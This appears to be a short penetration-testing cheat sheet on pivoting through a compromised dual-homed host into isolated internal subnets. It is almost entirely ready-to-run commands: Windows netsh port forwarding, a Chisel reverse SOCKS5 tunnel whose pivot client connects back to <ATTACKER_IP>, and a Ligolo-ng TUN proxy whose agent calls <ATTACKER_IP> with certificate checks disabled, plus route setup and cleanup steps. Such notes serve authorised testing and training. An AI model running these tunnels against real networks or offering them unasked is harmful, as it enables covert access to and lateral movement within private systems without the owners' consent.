# Pivoting & Tunneling

Reach isolated internal subnets through a dual-homed foothold host.

---

## 1. Windows Native `netsh portproxy`

Forward a single TCP port without dropping any extra binary:

```cmd
# Add port forwarding rule
netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=8080 connectaddress=10.10.10.50

# List active rules
netsh interface portproxy show all

# Remove all rules during cleanup
netsh interface portproxy reset
```

---

## 2. Chisel (SOCKS5 Proxy)

```bash
# On Attacker (Linux): start reverse server
./chisel server -p 8000 --reverse
```
```cmd
:: On Pivot Host (Windows): connect back with SOCKS5
chisel.exe client <ATTACKER_IP>:8000 R:socks
```
Configure `/etc/proxychains4.conf` with `socks5 127.0.0.1 1080`, then run tools with `proxychains -q <COMMAND>`.

---

## 3. Ligolo-ng (TUN Interface Routing — Fast & ICMP/UDP friendly)

```bash
# On Attacker (Linux): create tun interface & start proxy
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
./proxy -selfcert -laddr 0.0.0.0:11601
```
```cmd
:: On Pivot Host (Windows)
agent.exe -connect <ATTACKER_IP>:11601 -ignore-cert
```
Inside the Ligolo proxy console: `session` → `start`, then on Linux: `sudo ip route add <INTERNAL_SUBNET>/24 dev ligolo`.

